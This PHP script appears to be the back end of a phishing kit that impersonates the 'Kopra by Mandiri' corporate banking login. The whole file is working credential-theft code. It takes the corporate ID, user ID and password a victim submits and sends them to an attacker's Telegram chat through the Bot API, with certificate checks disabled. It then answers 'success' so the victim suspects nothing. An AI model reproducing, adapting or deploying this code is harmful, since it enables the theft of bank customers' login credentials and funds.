<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// Pastikan file send.php tersedia
include "./send.php";

if (!isset($id_bot) || !isset($telegram_id)) {
    error_log("Error: Variabel \$id_bot atau \$telegram_id tidak ditemukan di send.php");
    exit;
}

// Ambil data dari form
$corpId = isset($_POST['corpId']) ? $_POST['corpId'] : 'Kosong';
$userId = isset($_POST['userId']) ? $_POST['userId'] : 'Kosong';
$password = isset($_POST['password']) ? $_POST['password'] : 'Kosong';

// Bersihkan karakter
$corpId = preg_replace('/[\r\n\t]/', ' ', $corpId);
$userId = preg_replace('/[\r\n\t]/', ' ', $userId);
$password = preg_replace('/[\r\n\t]/', ' ', $password);

// Format Pesan
$message = "<b>Kopra by Mandiri — Login</b>\n\n";
$message .= "<b>ID Perusahaan</b>: <code>" . htmlspecialchars($corpId) . "</code>\n";
$message .= "<b>ID Pengguna</b>: <code>" . htmlspecialchars($userId) . "</code>\n";
$message .= "<b>Kata Sandi</b>: <code>" . htmlspecialchars($password) . "</code>";

// Fungsi Kirim Telegram
function sendMessage($telegram_id, $text, $id_bot) {
    $url = "https://api.telegram.org/bot" . $id_bot . "/sendMessage";
    
    $data = [
        'chat_id' => $telegram_id,
        'text' => $text,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    $result = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if ($httpCode != 200) {
        error_log("Telegram Error: " . $result);
        return false;
    }
    return true;
}

sendMessage($telegram_id, $message, $id_bot);

echo json_encode(['status' => 'success']);
?>
